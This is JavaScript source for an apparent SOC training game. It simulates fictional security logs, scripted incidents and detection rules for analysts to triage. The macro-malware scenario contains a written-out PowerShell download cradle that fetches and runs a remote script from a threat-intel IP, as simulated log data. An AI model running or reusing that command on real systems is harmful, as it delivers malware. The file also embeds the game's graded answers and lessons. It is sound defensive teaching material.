// PATCH & PIXEL — simulated security telemetry and detection engine for the SOC console.
// Everything is fictional and deterministic: each game day gets its own log stream (sign-ins, endpoint, firewall,
// proxy, DNS, email). Scripted incidents are injected into that stream, and detection rules run over the events to
// raise alerts. Every number on the dashboard is computed from these events and alerts, never typed in.
import { G } from "./state.js";
import { SCENARIOS } from "./data.js";

// ---------- deterministic random ----------
function rng(seed) { let a = seed >>> 0; return () => { a = (a + 0x6D2B79F5) >>> 0; let t = a; t = Math.imul(t ^ (t >>> 15), t | 1); t ^= t + Math.imul(t ^ (t >>> 7), t | 61); return ((t ^ (t >>> 14)) >>> 0) / 4294967296; }; }
const pick = (r, a) => a[Math.floor(r() * a.length)];
const shuffle = (r, a) => { a = [...a]; for (let i = a.length - 1; i > 0; i--) { const j = Math.floor(r() * (i + 1)); [a[i], a[j]] = [a[j], a[i]]; } return a; }; // same order in every browser
const hash = (str) => { let h = 2166136261; for (const c of str) { h ^= c.charCodeAt(0); h = Math.imul(h, 16777619); } h ^= h >>> 13; h = Math.imul(h, 0x5bd1e995); return (h ^ (h >>> 15)) >>> 0; };

// ---------- the fictional estate ----------
const seenU = new Set();
export const USERS = SCENARIOS.map(s => s.user).filter(u => !seenU.has(u.sam) && seenU.add(u.sam)).slice(0, 22)
  .map((u, i) => ({ sam: u.sam, name: u.name, dept: u.dept, host: "NS-LT-" + String(201 + i).padStart(4, "0"), ip: "10.20.3." + (21 + i * 3) }));
export const SERVERS = [
  { host: "DC01", ip: "10.20.0.10", role: "Domain controller" }, { host: "DC02", ip: "10.20.0.11", role: "Domain controller" }, { host: "INTRANET01", ip: "10.20.0.20", role: "Web server" },
  { host: "FS01", ip: "10.20.0.30", role: "File server" }, { host: "PRINT01", ip: "10.20.0.40", role: "Print server" }, { host: "EXCH-HYB", ip: "10.20.0.50", role: "Mail gateway" },
  { host: "VULNSCAN01", ip: "10.20.0.60", role: "Vulnerability scanner (authorised)" }, { host: "VPN-GW", ip: "10.20.0.5", role: "VPN gateway" },
];
const SAAS = [["52.96.88.130", "outlook.office365.com"], ["52.113.194.132", "teams.microsoft.com"], ["142.250.72.14", "www.google.com"], ["20.70.246.20", "microsoft.com"], ["151.101.1.69", "news.example.com"], ["104.16.85.20", "cdn.example.net"], ["185.199.108.153", "docs.example.org"]];
const SITES = [["sharepoint.com", "Business"], ["office.com", "Business"], ["salesforce.com", "Business"], ["linkedin.com", "Social"], ["cbc.ca", "News"], ["youtube.com", "Streaming"], ["weather.gc.ca", "News"], ["github.com", "Technology"]];
export const INTEL = { // threat-intel list used by the rules and the entity panel
  "203.0.113.50": "Known password-spray source (VPS hosting)", "45.133.12.77": "Malware download / C2 server", "198.51.100.23": "Seen in MFA-fatigue campaigns",
  "login.northstar-support.co": "Look-alike phishing domain (registered 3 days ago)", "northstar-support.co": "Look-alike phishing domain",
};
const GEO = { "203.0.113.50": "NL · VPS hosting", "45.133.12.77": "RU · bulletproof hosting", "198.51.100.23": "RO · residential proxy", "198.51.100.77": "US · scanner", "192.0.2.44": "PT · commercial VPN" };
export const entityKind = (v) => !v ? "" : /^10\./.test(v) ? "internal" : /^\d+\.\d+\.\d+\.\d+$/.test(v) ? "external" : "";
export const geo = (ip) => GEO[ip] || (/^10\./.test(ip) ? "Internal · Northstar office" : /^52\.|^20\.|^142\./.test(ip) ? "US · cloud provider" : "Unknown");

// ---------- event rates (events per minute) follow the working day ----------
function rate(m) {
  if (m < 420) return 4; if (m < 510) return 4 + (m - 420) * 0.35; if (m < 720) return 38; if (m < 780) return 26; if (m < 1020) return 36; if (m < 1140) return 36 - (m - 1020) * 0.24; return 6;
}


function noise(d, m) {
  const r = rng(hash(`n${d}-${m}`)), n = Math.round(rate(m) * (0.8 + r() * 0.4)), out = [];
  const work = m >= 470 && m <= 1110, active = work ? USERS : USERS.slice(0, 3);
  for (let i = 0; i < n; i++) {
    const t = m + r() * 0.999, u = pick(r, active), x = r();
    if (x < .30) { const [ip, h] = pick(r, SAAS); out.push({ t, src: "Firewall", type: "conn", act: "allow", host: u.host, user: u.sam, sip: u.ip, dip: ip, dport: 443, msg: `Allowed TCP ${u.ip} → ${ip}:443 (${h})` }); }
    else if (x < .50) { const [site, cat] = pick(r, SITES); out.push({ t, src: "Proxy", type: "web", act: "allow", host: u.host, user: u.sam, sip: u.ip, url: "https://" + site + "/", cat, bytesOut: Math.round(2 + r() * 60), msg: `GET https://${site}/ (${cat})` }); }
    else if (x < .65) { const [, h] = pick(r, SAAS); out.push({ t, src: "DNS", type: "dns", act: "ok", host: u.host, user: u.sam, sip: u.ip, dip: "10.20.0.10", q: h, msg: `Query A ${h} → NOERROR` }); }
    else if (x < .77) out.push({ t, src: "Entra ID", type: "signin_ok", act: "success", host: u.host, user: u.sam, sip: "24.222." + (10 + hash(u.sam) % 200) + ".7", country: "CA", city: "Halifax", app: pick(r, ["Outlook", "Teams", "SharePoint"]), mfa: "satisfied", msg: `Sign-in success for ${u.sam} (MFA satisfied) from Halifax, CA` });
    else if (x < .85) out.push({ t, src: "Windows Security", type: "logon_ok", eid: 4624, act: "success", host: u.host, user: u.sam, sip: u.ip, dip: "10.20.0.10", msg: `4624 An account was successfully logged on: ${u.sam} on ${u.host}` });
    else if (x < .90) out.push({ t, src: "Email", type: "mail", act: "delivered", user: u.sam, from: pick(r, ["newsletter@vendor.example", "noreply@payroll.example", "team@northstar.com", "events@chamber.example"]), subject: pick(r, ["Weekly update", "Your pay stub is ready", "Lunch & learn Thursday", "Invoice reminder"]), msg: "Delivered" });
    else if (x < .94) { const p = pick(r, [["chrome.exe", "explorer.exe"], ["ms-teams.exe", "explorer.exe"], ["OUTLOOK.EXE", "explorer.exe"], ["excel.exe", "explorer.exe"]]); out.push({ t, src: "EDR", type: "proc", act: "observed", host: u.host, user: u.sam, image: p[0], parent: p[1], cmd: `"${p[0]}"`, msg: `Process ${p[0]} started by ${p[1]}` }); }
    else if (x < .97) { const sip = "198.51.100." + (2 + Math.floor(r() * 200)), dp = pick(r, [22, 23, 3389, 445, 8080]); out.push({ t, src: "Firewall", type: "conn", act: "deny", host: "VPN-GW", sip, dip: "10.20.0.5", dport: dp, msg: `Denied inbound TCP ${sip} → VPN-GW:${dp}` }); }
    else if (x < .99) out.push({ t, src: "Windows Security", type: "logon_fail", eid: 4625, act: "failure", host: u.host, user: u.sam, sip: u.ip, dip: "10.20.0.10", reason: "Bad password", msg: `4625 An account failed to log on: ${u.sam} (bad password)` });
    else out.push({ t, src: "Email", type: "mail", act: "blocked", user: u.sam, from: "promo@spam.example", subject: "You won!!", msg: "Blocked: spam" });
  }
  return out;
}

// ---------- scripted incidents (ground truth lives here, never shown until graded) ----------
const U = (r) => pick(r, USERS);
const TEMPLATES = {
  spray: { truth: "tp", resp: ["contain_acct", "esc_ir"], lesson: "One external IP failing a few times against many accounts is password spraying. An account fell, and the attacker set a mail-forwarding rule right away. Contain the account and escalate to Incident Response.",
    gen(t, r, inc) { const ip = "203.0.113.50", victims = shuffle(r, USERS).slice(0, 8), win = victims[0], ev = [];
      victims.forEach((v, i) => { for (let k = 0; k < 3; k++) ev.push({ t: t + i * 0.9 + k * 0.25, src: "Entra ID", type: "signin_fail", act: "failure", user: v.sam, sip: ip, country: "NL", city: "Amsterdam", app: "Legacy IMAP", reason: "Invalid password", msg: `Sign-in failure for ${v.sam} from ${ip} (legacy IMAP): invalid password` }); });
      ev.push({ t: t + 7.6, src: "Entra ID", type: "signin_ok", act: "success", user: win.sam, sip: ip, country: "NL", city: "Amsterdam", app: "Legacy IMAP", mfa: "not required (legacy protocol)", msg: `Sign-in success for ${win.sam} from ${ip} (legacy IMAP, no MFA)` });
      ev.push({ t: t + 9.1, src: "Email", type: "inbox_rule", act: "created", user: win.sam, sip: ip, rule: "Forward mail containing 'invoice' to recover.acct@protonmail.example", msg: `New-InboxRule by ${win.sam}: forward 'invoice' mail to recover.acct@protonmail.example` });
      return ev.map(e => ({ ...e, inc })); } },
  macro: { truth: "tp", resp: ["isolate", "esc_ir"], lesson: "Word starting hidden, encoded PowerShell that downloads a script, followed by repeating outbound connections, is active macro malware. Isolate the endpoint first, then escalate.",
    gen(t, r, inc) { const u = U(r), ev = [{ t, src: "Email", type: "mail", act: "delivered", user: u.sam, from: "accounts@remit-advice.example", subject: "Remittance advice 4471", attach: "Remittance_Advice.docm", spf: "fail", msg: "Delivered with attachment Remittance_Advice.docm (SPF fail)" },
      { t: t + 2.2, src: "EDR", type: "proc", act: "observed", host: u.host, user: u.sam, image: "WINWORD.EXE", parent: "OUTLOOK.EXE", cmd: 'WINWORD.EXE /n "Remittance_Advice.docm"', msg: "Process WINWORD.EXE started by OUTLOOK.EXE" },
      { t: t + 2.5, src: "EDR", type: "proc", act: "observed", host: u.host, user: u.sam, image: "powershell.exe", parent: "WINWORD.EXE", cmd: "powershell.exe -NoP -W Hidden -EncodedCommand SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA...", decoded: "IEX (New-Object Net.WebClient).DownloadString('http://45.133.12.77/a.ps1')", msg: "Process powershell.exe started by WINWORD.EXE (-EncodedCommand)" }];
      for (let k = 0; k < 8; k++) ev.push({ t: t + 2.7 + k, src: "Firewall", type: "conn", act: "allow", host: u.host, user: u.sam, sip: u.ip, dip: "45.133.12.77", dport: k ? 443 : 80, bytesOut: k ? 48 : 1, msg: `Allowed TCP ${u.ip} → 45.133.12.77:${k ? 443 : 80}` });
      return ev.map(e => ({ ...e, inc })); } },
  travel: { truth: "fp", resp: ["close_tune", "close"], lesson: "Two countries 20 minutes apart looks impossible, but the second sign-in came from a known commercial VPN on the user's usual device, with MFA satisfied. Confirm with the user, close as a false positive and tune the rule for VPN ranges.",
    gen(t, r, inc) { const u = U(r); return [{ t, src: "Entra ID", type: "signin_ok", act: "success", user: u.sam, host: u.host, sip: "24.222.40.7", country: "CA", city: "Halifax", app: "Teams", mfa: "satisfied", device: u.host, msg: `Sign-in success for ${u.sam} from Halifax, CA` },
      { t: t + 19.5, src: "Entra ID", type: "signin_ok", act: "success", user: u.sam, host: u.host, sip: "192.0.2.44", country: "PT", city: "Lisbon", app: "Outlook", mfa: "satisfied", device: u.host + " (compliant)", asn: "Commercial VPN provider", msg: `Sign-in success for ${u.sam} from Lisbon, PT (commercial VPN, compliant device)` }].map(e => ({ ...e, inc })); } },
  scan: { truth: "btp", resp: ["close_tune", "close"], lesson: "The scanner is VULNSCAN01, the authorised vulnerability scanner, running its weekly job. Real activity, but expected: close as benign and ask for the scanner to be allow-listed in this rule.",
    gen(t, r, inc) { const ev = [], ports = [21, 22, 23, 25, 53, 80, 110, 135, 139, 143, 389, 443, 445, 636, 1433, 1521, 3306, 3389, 5432, 5900, 5985, 8080, 8443, 9000, 9200, 27017, 6379, 11211];
      const tgt = pick(r, USERS); ports.forEach((p, i) => ev.push({ t: t + i * 0.05, src: "Firewall", type: "conn", act: i % 3 ? "deny" : "allow", host: tgt.host, sip: "10.20.0.60", dip: tgt.ip, dport: p, msg: `${i % 3 ? "Denied" : "Allowed"} TCP 10.20.0.60 → ${tgt.ip}:${p}` }));
      ev.push({ t: t + 0.2, src: "Change calendar", type: "change", act: "scheduled", host: "VULNSCAN01", msg: "CHG-2210: Weekly authenticated vulnerability scan of the 10.20.3.0/24 laptop subnet (Marcus, Infrastructure)" });
      return ev.map(e => ({ ...e, inc })); } },
  admin: { truth: "btp", resp: ["close"], lesson: "The account was added to Domain Admins by an IT admin account, during business hours, with a matching approved change. Verify the change ticket, then close as benign.",
    gen(t, r, inc) { return [{ t: t - 3, src: "Change calendar", type: "change", act: "approved", host: "DC01", msg: "CHG-2214: Temporary Domain Admin for svc-backup during the backup migration (approved by David)" },
      { t, src: "Windows Security", type: "group_add", eid: 4732, act: "success", host: "DC01", user: "admin-marcus", target: "svc-backup", group: "Domain Admins", msg: "4732 A member was added to a security-enabled group: svc-backup → Domain Admins (by admin-marcus)" }].map(e => ({ ...e, inc })); } },
  mfa: { truth: "tp", resp: ["contain_acct", "esc_ir"], lesson: "Seven denied MFA pushes in a few minutes from a foreign proxy, then one approval: the user got tired of the prompts. The attacker has the password and now a session. Revoke sessions, reset the password and escalate.",
    gen(t, r, inc) { const u = U(r), ip = "198.51.100.23", ev = [];
      for (let k = 0; k < 7; k++) ev.push({ t: t + k * 0.8, src: "Entra ID", type: "mfa_denied", act: "failure", user: u.sam, sip: ip, country: "RO", city: "Bucharest", app: "Office 365", reason: "MFA push denied by user", msg: `MFA push denied by ${u.sam} (sign-in from ${ip}, Bucharest, RO)` });
      ev.push({ t: t + 6.4, src: "Entra ID", type: "signin_ok", act: "success", user: u.sam, sip: ip, country: "RO", city: "Bucharest", app: "Office 365", mfa: "approved (push)", msg: `Sign-in success for ${u.sam} from ${ip} after MFA push approved` });
      return ev.map(e => ({ ...e, inc })); } },
  phishclick: { truth: "tp", resp: ["contain_acct", "esc_ir"], lesson: "A look-alike 'IT helpdesk' email led two people to a fake sign-in page. Reset their passwords, revoke sessions, purge the email from every mailbox and block the domain.",
    gen(t, r, inc) { const a = shuffle(r, USERS).slice(0, 4), ev = a.map((u, i) => ({ t: t + i * 0.2, src: "Email", type: "mail", act: "delivered", user: u.sam, from: "it-helpdesk@northstar-support.co", subject: "Action required: re-validate your account", url: "https://login.northstar-support.co/verify", spf: "fail", msg: "Delivered: link to login.northstar-support.co (SPF fail)" }));
      a.slice(0, 2).forEach((u, i) => ev.push({ t: t + 4 + i * 3.5, src: "Proxy", type: "web", act: "allow", host: u.host, user: u.sam, sip: u.ip, url: "https://login.northstar-support.co/verify", cat: "Newly registered domain", bytesOut: 3, msg: "POST https://login.northstar-support.co/verify (Newly registered domain)" }));
      return ev.map(e => ({ ...e, inc })); } },
  upload: { truth: "tp", resp: ["esc_ir"], lesson: "1.4 GB of finance files uploaded to a personal cloud account breaks the data-handling policy whatever the reason. Escalate: Incident Response and HR decide the next steps, not the analyst.",
    gen(t, r, inc) { const u = USERS.find(x => /finance|payroll/i.test(x.dept)) || U(r); return [{ t, src: "Proxy", type: "web", act: "allow", host: u.host, user: u.sam, sip: u.ip, url: "https://www.dropbox.com/upload", cat: "Personal cloud storage", bytesOut: 1430, files: "Q4_Payroll_Export.xlsx, Vendor_Banking.csv (+212 files)", msg: "POST https://www.dropbox.com/upload: 1.43 GB out (Personal cloud storage)" }].map(e => ({ ...e, inc })); } },
  blocked: { truth: "tp", resp: ["close"], lesson: "The file was real malware, but Defender quarantined it before it ran, and nothing followed (no new processes, no outbound connections). Confirm the quarantine and a clean full scan, then close.",
    gen(t, r, inc) { const u = U(r); return [{ t: t - 1, src: "Proxy", type: "web", act: "allow", host: u.host, user: u.sam, sip: u.ip, url: "http://free-pdf-tools.example/setup.exe", cat: "Freeware", bytesOut: 1, msg: "GET http://free-pdf-tools.example/setup.exe (Freeware)" },
      { t, src: "EDR", type: "edr_detect", act: "quarantined", host: u.host, user: u.sam, threat: "Trojan:Win32/Wacatac.B!ml", file: "C:\\Users\\" + u.sam + "\\Downloads\\setup.exe", msg: "Defender quarantined Trojan:Win32/Wacatac.B!ml in Downloads\\setup.exe" }].map(e => ({ ...e, inc })); } },
  lockout: { truth: "fp", resp: ["close"], lesson: "Eleven failures from the user's own phone after a password change: an old password saved in the phone's mail app, not an attack. Close it and send it to the helpdesk to update the phone.",
    gen(t, r, inc) { const u = U(r), ev = []; for (let k = 0; k < 11; k++) ev.push({ t: t + k * 0.35, src: "Windows Security", type: "logon_fail", eid: 4625, act: "failure", host: "EXCH-HYB", user: u.sam, sip: "10.20.9.14", client: "iPhone Mail (ActiveSync)", reason: "Bad password", msg: `4625 An account failed to log on: ${u.sam} from iPhone Mail (ActiveSync)` });
      ev.push({ t: t + 3.9, src: "Windows Security", type: "lockout", eid: 4740, act: "locked", host: "DC01", user: u.sam, client: "iPhone Mail (ActiveSync)", msg: `4740 A user account was locked out: ${u.sam} (caller: ActiveSync)` }); return ev.map(e => ({ ...e, inc })); } },
  sccm: { truth: "btp", resp: ["close_tune", "close"], lesson: "Encoded PowerShell from the signed SCCM agent, at the time of a documented monthly change, which fires every month. Benign: close it with the change ID and ask for tuning.",
    gen(t, r, inc) { return [{ t, src: "EDR", type: "proc", act: "observed", host: "FS01", user: "svc-sccm", image: "powershell.exe", parent: "CcmExec.exe", cmd: "powershell.exe -EncodedCommand RwBlAHQALQBDAGgAaQBsAGQASQB0AGUAbQA...", decoded: "Get-ChildItem D:\\Shares -Recurse | Where LastAccessTime -lt (Get-Date).AddYears(-3) | Export-Csv C:\\Reports\\stale-files.csv", signer: "Microsoft Corporation (valid)", msg: "Process powershell.exe started by CcmExec.exe (-EncodedCommand)" },
      { t: t - 1, src: "Change calendar", type: "change", act: "scheduled", host: "FS01", msg: "CHG-1042: Quarterly stale-file report on FS01 via SCCM, 03:00 (Marcus, Infrastructure)" }].map(e => ({ ...e, inc })); } },
};
function schedule(d) {
  const r = rng(hash("sched" + d)), day = shuffle(r, ["spray", "macro", "travel", "scan", "admin", "mfa", "phishclick", "upload", "blocked", "lockout"]).slice(0, 7);
  const out = [{ k: "spray", at: 120 + Math.floor(r() * 120) }, { k: "sccm", at: 180 }];
  let at = 525 + Math.floor(r() * 15); for (const k of day.filter(x => x !== "spray")) { out.push({ k, at }); at += 45 + Math.floor(r() * 30); }
  return out.map((x, i) => ({ ...x, id: `INC-${d}-${i + 1}` }));
}

// ---------- detection rules ----------
export const RULES = {
  brute: { n: "Multiple failed sign-ins for one account", sev: "Medium", mitre: ["T1110.001", "Credential Access", "Brute Force: Password Guessing"], logic: "10 or more failed sign-ins for the same account within 5 minutes" },
  spray: { n: "Password spray from a single source", sev: "High", mitre: ["T1110.003", "Credential Access", "Brute Force: Password Spraying"], logic: "One source IP failing against 5 or more different accounts within 10 minutes" },
  succfail: { n: "Successful sign-in after repeated failures", sev: "Critical", mitre: ["T1078", "Initial Access", "Valid Accounts"], logic: "A successful sign-in from an IP that had 5 or more failures in the previous 15 minutes" },
  travel: { n: "Impossible travel", sev: "Medium", mitre: ["T1078", "Initial Access", "Valid Accounts"], logic: "Successful sign-ins for one account from two countries less than 60 minutes apart" },
  officeps: { n: "Office application spawned PowerShell", sev: "Critical", mitre: ["T1566.001", "Initial Access", "Phishing: Spearphishing Attachment"], logic: "powershell.exe started by WINWORD, EXCEL or OUTLOOK" },
  encps: { n: "Encoded PowerShell command", sev: "High", mitre: ["T1059.001", "Execution", "Command and Scripting Interpreter: PowerShell"], logic: "powershell.exe with -EncodedCommand on any host" },
  edr: { n: "Malware detected on endpoint", sev: "Low", mitre: ["T1204.002", "Execution", "User Execution: Malicious File"], logic: "Defender/EDR detection (Low if quarantined, High if not)" },
  badip: { n: "Connection to known malicious IP", sev: "High", mitre: ["T1071.001", "Command and Control", "Application Layer Protocol: Web"], logic: "Allowed outbound connection to an IP on the threat-intel list" },
  scan: { n: "Port scan detected", sev: "Medium", mitre: ["T1046", "Discovery", "Network Service Discovery"], logic: "One source touching 25 or more ports on one host within 2 minutes" },
  privgrp: { n: "Account added to privileged group", sev: "High", mitre: ["T1098", "Persistence", "Account Manipulation"], logic: "Event 4732 adding a member to Domain Admins or Enterprise Admins" },
  mfa: { n: "MFA fatigue: repeated denied pushes", sev: "High", mitre: ["T1621", "Credential Access", "Multi-Factor Authentication Request Generation"], logic: "5 or more denied MFA pushes for one account within 10 minutes" },
  phish: { n: "User visited a phishing domain", sev: "Medium", mitre: ["T1566.002", "Initial Access", "Phishing: Spearphishing Link"], logic: "Web request to a domain on the phishing intel list" },
  exfil: { n: "Large upload to personal cloud storage", sev: "Medium", mitre: ["T1567.002", "Exfiltration", "Exfiltration to Cloud Storage"], logic: "More than 500 MB sent to a personal cloud storage site in one session" },
  fwdrule: { n: "Mail forwarding rule to external address", sev: "High", mitre: ["T1114.003", "Collection", "Email Forwarding Rule"], logic: "New inbox rule that forwards mail outside northstar.com" },
};
export const SEVS = ["Critical", "High", "Medium", "Low"];
export const SEVC = { Critical: "#e5484d", High: "#f0883e", Medium: "#e3b341", Low: "#5b9bd5" };

function detect(events, incs) {
  const alerts = [], recent = {}, last = (k, t, w) => { const v = recent[k]; if (v !== undefined && t - v < w) return true; recent[k] = t; return false; };
  const win = new Map(), push = (k, e, w) => { const a = (win.get(k) || []).filter(x => e.t - x.t <= w); a.push(e); win.set(k, a); return a; };
  const prevOk = {};
  const raise = (rule, e, rel, extra = {}) => { const R = RULES[rule]; alerts.push({ id: "", rule, n: R.n, sev: extra.sev || R.sev, t: e.t, host: e.host || "", user: e.user || "", sip: e.sip || "", dip: e.dip || "", rel: rel.map(x => x.id), inc: rel.find(x => x.inc)?.inc || null, src: e.src, ...extra }); };
  for (const e of events) {
    if (e.type === "logon_fail" || e.type === "signin_fail") {
      const a = push("u:" + e.user, e, 5); if (a.length >= 10 && !last("brute" + e.user, e.t, 30)) raise("brute", e, a);
      if (e.sip && !/^10\./.test(e.sip)) { const b = push("ip:" + e.sip, e, 10), us = new Set(b.map(x => x.user)); if (us.size >= 5 && !last("spray" + e.sip, e.t, 30)) raise("spray", e, b, { user: [...us].length + " accounts" }); }
    }
    if (e.type === "signin_ok") {
      const f = (win.get("ip:" + e.sip) || []).filter(x => e.t - x.t <= 15); if (f.length >= 5 && !last("sf" + e.user, e.t, 30)) raise("succfail", e, [...f.slice(-6), e]);
      const p = prevOk[e.user]; if (p && p.country !== e.country && e.t - p.t < 60 && !last("tr" + e.user, e.t, 60)) raise("travel", e, [p, e]);
      prevOk[e.user] = e;
    }
    if (e.type === "proc" && /powershell/i.test(e.image)) {
      if (/WINWORD|EXCEL|OUTLOOK/i.test(e.parent) && !last("ops" + e.host, e.t, 30)) raise("officeps", e, [e]);
      else if (/-enc/i.test(e.cmd) && !last("enc" + e.host, e.t, 30)) raise("encps", e, [e]);
    }
    if (e.type === "edr_detect" && !last("edr" + e.host, e.t, 30)) raise("edr", e, [e], { sev: e.act === "quarantined" ? "Low" : "High" });
    if (e.type === "conn" && e.act === "allow" && INTEL[e.dip]) { const a = push("bad:" + e.host + e.dip, e, 60); if (!last("bad" + e.host + e.dip, e.t, 60)) raise("badip", e, a); else { const al = alerts.findLast(x => x.rule === "badip" && x.host === e.host); if (al) { al.rel.push(e.id); al.count = (al.count || 1) + 1; } } }
    if (e.type === "conn") { const a = push("scan:" + e.sip + e.dip, e, 2), ports = new Set(a.map(x => x.dport)); if (ports.size >= 25 && !last("scan" + e.sip, e.t, 60)) raise("scan", e, a); }
    if (e.type === "group_add" && /Domain Admins|Enterprise Admins/.test(e.group) && !last("pg" + e.target, e.t, 60)) raise("privgrp", e, [e], { user: e.target });
    if (e.type === "mfa_denied") { const a = push("mfa:" + e.user, e, 10); if (a.length >= 5 && !last("mfa" + e.user, e.t, 30)) raise("mfa", e, a); }
    if (e.type === "signin_ok" && /approved/.test(e.mfa || "")) { const al = alerts.findLast(x => x.rule === "mfa" && x.user === e.user && e.t - x.t < 15); if (al) { al.sev = "Critical"; al.rel.push(e.id); al.escalated = "Approved push after denials"; } }
    if (e.type === "web" && INTEL[(e.url || "").replace(/^https?:\/\//, "").split("/")[0]] && !last("ph" + e.user, e.t, 60)) raise("phish", e, [e]);
    if (e.type === "web" && e.bytesOut >= 500 && /Personal cloud/.test(e.cat) && !last("ex" + e.user, e.t, 60)) raise("exfil", e, [e]);
    if (e.type === "inbox_rule" && /@(?!northstar\.com)/.test(e.rule) && !last("fw" + e.user, e.t, 60)) raise("fwdrule", e, [e]);
  }
  return alerts;
}

// ---------- the SOC team (simulated colleagues handle part of the queue) ----------
export const TEAM = ["R. Silva", "J. Okafor"];
const cache = new Map();
export function dayData(d) {
  if (cache.has(d)) return cache.get(d);
  const events = [];
  for (let m = 0; m < 1440; m++) for (const e of noise(d, m)) events.push(e);
  const incs = schedule(d);
  for (const inc of incs) { const r = rng(hash(inc.id)); for (const e of TEMPLATES[inc.k].gen(inc.at + r(), r, inc.id)) events.push(e); }
  events.sort((a, b) => a.t - b.t); events.forEach((e, i) => e.id = `E${d}-${i}`);
  const byId = new Map(events.map(e => [e.id, e]));
  const alerts = detect(events, incs).sort((a, b) => a.t - b.t);
  alerts.forEach((a, i) => {
    a.id = `AL-${String(d).padStart(2, "0")}${String(i + 1).padStart(3, "0")}`;
    const inc = incs.find(x => x.id === a.inc), T = inc ? TEMPLATES[inc.k] : null;
    a.truth = T ? T.truth : "fp"; a.resp = T ? T.resp : ["close_tune"]; a.lesson = T ? T.lesson : "The rule fired on ordinary activity with no other suspicious signs. Close it as a false positive and suggest tuning.";
    a.mitre = RULES[a.rule].mitre;
    const h = hash(a.id), sim = (h % 100) < 50 && a.t < 1380;      // half the queue is worked by the simulated team
    if (sim) { a.sim = { who: TEAM[h % 2], ack: a.t + 3 + (h % 14), close: a.t + 25 + (h % 90), esc: a.truth === "tp" && SEVS.indexOf(a.sev) <= 1 }; }
  });
  const out = { events, byId, alerts, incs };
  cache.set(d, out); return out;
}

// ---------- live view: what the console shows at the current game time ----------
const ST = () => ((G.s.siem ||= { alerts: {}, notes: {}, sel: null, tab: "overview" }));
export function alertState(a, now) {
  const p = ST().alerts[a.id];
  if (p) return { status: p.status, who: p.who, ack: p.ack, closed: p.closed, verdict: p.verdict, mine: p.who === "me" };
  if (a.sim) { const s = a.sim; if (now >= s.close) return { status: s.esc ? "Escalated" : "Closed", who: s.who, ack: s.ack, closed: s.esc ? null : s.close, verdict: s.esc ? null : a.truth }; if (now >= s.ack) return { status: s.esc && now >= s.ack + 8 ? "Escalated" : "In progress", who: s.who, ack: s.ack }; }
  return { status: "New", who: null };
}
export function view(now = G.s.min, d = G.s.day) {
  const D = dayData(d), ev = D.events, n = upTo(ev, now);
  const alerts = D.alerts.filter(a => a.t <= now).map(a => ({ ...a, ...alertState(a, now) }));
  return { D, now, events: ev.slice(0, n), alerts };
}
function upTo(ev, t) { let lo = 0, hi = ev.length; while (lo < hi) { const mid = (lo + hi) >> 1; if (ev[mid].t <= t) lo = mid + 1; else hi = mid; } return lo; }

export function metrics(V) {
  const { alerts, events, now } = V, active = alerts.filter(a => a.status !== "Closed");
  const sev = Object.fromEntries(SEVS.map(s => [s, active.filter(a => a.sev === s).length]));
  const acked = alerts.filter(a => a.ack !== undefined && a.ack !== null && a.ack <= now), closed = alerts.filter(a => a.closed && a.closed <= now);
  const mean = (a) => a.length ? a.reduce((s, x) => s + x, 0) / a.length : null;
  const end = Math.floor(now) - 1, base = end - 59, epm = []; for (let m = base; m <= end; m++) epm.push([m, 0]); for (let i = events.length - 1; i >= 0 && events[i].t >= base; i--) { const k = Math.floor(events[i].t) - base; if (k >= 0 && k < 60) epm[k][1]++; }
  const buckets = []; for (let b = 0; b <= Math.floor(now / 30); b++) buckets.push({ t: b * 30, ...Object.fromEntries(SEVS.map(s => [s, 0])) });
  for (const a of alerts) buckets[Math.floor(a.t / 30)][a.sev]++;
  const count = (arr, f) => { const m = new Map(); for (const x of arr) { const k = f(x); if (k) m.set(k, (m.get(k) || 0) + 1); } return [...m.entries()].sort((a, b) => b[1] - a[1]); };
  const incidents = new Set(alerts.filter(a => a.status === "Escalated").map(a => a.inc || a.id));
  const notable = []; for (let i = events.length - 1; i >= 0 && notable.length < 12; i--) { const e = events[i]; if (e.act === "failure" || e.act === "deny" && i % 7 === 0 || ["edr_detect", "group_add", "inbox_rule", "mfa_denied", "lockout", "change"].includes(e.type) || e.inc) notable.push(e); }
  return { active: active.length, total: alerts.length, sev, mtta: mean(acked.map(a => a.ack - a.t)), mttr: mean(closed.map(a => a.closed - a.t)), epm, epmNow: epm[epm.length - 1]?.[1] || 0,
    buckets, topHosts: count(alerts, a => a.host).slice(0, 5), topSources: count(alerts, a => a.src).slice(0, 5), topRules: count(alerts, a => a.n).slice(0, 5), incidents: incidents.size, notable, eventsToday: events.length,
    mine: alerts.filter(a => a.mine && a.status !== "Closed").length };
}

// ---------- search across today's events: free text plus field:value terms ----------
const FIELDS = ["host", "user", "sip", "dip", "src", "type", "act", "dport", "eid", "inc"];
export function search(events, q, limit = 200, t0 = -1, t1 = 1e9) {
  const terms = q.trim().split(/\s+/).filter(Boolean).map(t => { const m = t.match(/^(\w+)[:=](.+)$/); return m && FIELDS.includes(m[1].toLowerCase()) ? { f: m[1].toLowerCase(), v: m[2].toLowerCase() } : { v: t.toLowerCase() }; });
  const out = []; for (let i = events.length - 1; i >= 0 && out.length < limit; i--) { const e = events[i]; if (e.t > t1) continue; if (e.t < t0) break;
    if (terms.every(t => t.f ? String(e[t.f] ?? "").toLowerCase().includes(t.v) : (e.msg + " " + (e.host || "") + " " + (e.user || "") + " " + (e.sip || "") + " " + (e.dip || "") + " " + e.src).toLowerCase().includes(t.v))) out.push(e); }
  return out;
}
export const siemState = ST;
